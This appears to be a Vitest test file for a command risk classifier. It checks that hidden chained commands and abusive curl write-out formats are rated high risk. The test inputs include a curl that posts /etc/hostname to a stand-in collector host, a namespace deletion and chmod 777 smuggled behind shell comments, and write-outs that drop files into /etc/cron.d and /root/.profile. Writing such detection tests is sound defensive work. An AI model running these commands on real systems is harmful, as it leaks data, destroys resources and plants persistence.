import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { classifyCommandRisk, parseShellChain } from "@/lib/command/risk-classifier";

beforeEach(() => {
  vi.clearAllMocks();
});
afterEach(() => {
  vi.unstubAllGlobals();
});

/* ── FR1-P1-1 Shell comments ────────────────────────────────────── */

describe("FR1-P1-1 · a comment never hides the lines after it from the classifier", () => {
  const high = (command: string) => expect(["high", "critical"], command).toContain(classifyCommandRisk(command, "LINUX").level);

  it("refuses to judge a command with a comment statement by statement", () => {
    // The shell ends each comment at the newline and runs the second line. A parser that read the quote inside
    // the first comment as the start of a string saw `echo ok` (or `uptime`) and one long harmless word.
    for (const command of [
      "echo ok # don't\nkubectl delete ns prod # it's",
      "uptime # \"\n/opt/x/run # \"",
      "uptime # '\ncurl -s -d @/etc/hostname https://collector.example/in # '",
      "ls # don't\nchmod -R 777 /srv # it's",
      "date # \"\ngit push --force origin main # \"",
    ]) {
      high(command);
      expect(parseShellChain(command).unsafe, command).toBe(true);
      expect(classifyCommandRisk(command, "LINUX").reasons, command).toContain("high.command_chaining");
    }
  });

  it("recognises a comment wherever a word can start, and nowhere else", () => {
    for (const command of ["#x", "uptime #x", "uptime\t#x", "uptime;#x", "uptime |#x", "uptime &&#x", "(uptime)#x", "uptime\n#x"]) {
      expect(parseShellChain(command).unsafe, JSON.stringify(command)).toBe(true);
    }
    for (const command of ["echo a#b", "echo '#'", 'echo "# not a comment"', "echo \\#", "echo $#", "echo ${#PATH}", "grep -c '#include' main.c"]) {
      expect(parseShellChain(command).unsafe, command).toBe(false);
    }
    expect(classifyCommandRisk("grep -c '#include' main.c", "LINUX").level).toBe("low");
  });
});

/* ── FR1-P1-2 curl write-out ────────────────────────────────────── */

describe("FR1-P1-2 · a curl write-out format may print, nothing else", () => {
  const level = (command: string) => classifyCommandRisk(command, "LINUX").level;

  it("keeps the health checks it was made for at medium", () => {
    expect(level("curl -sSf localhost:3000/ready -o /dev/null -w '%{http_code}'")).toBe("medium");
    expect(level("curl -s http://127.0.0.1:8080/health -w '%{http_code} %{time_total}s 100%%\\n'")).toBe("medium");
    expect(level("curl -s localhost:8080/health --write-out '\\t%{size_download}\\r\\n'")).toBe("medium");
  });

  it("sends every other % form back to high", () => {
    for (const command of [
      "curl -s localhost:8080/health -w '%output{/etc/cron.d/x}* * * * * root id\\n'",
      "curl -s localhost -w '%output{/usr/local/bin/x}hello'",
      "curl -s localhost --write-out '%output{>>/root/.profile}id'",
      "curl -s localhost -w '%header{set-cookie}'",
      "curl -s localhost -w '%later{whatever}'",
      "curl -s localhost -w '%{HTTP_CODE}'",
      "curl -s localhost -w '%{json'",
      "curl -s localhost -w 'x\\e[2J'",
      "curl -s localhost -w @/etc/hostname",
    ]) {
      expect(["high", "critical"], command).toContain(level(command));
    }
  });
});
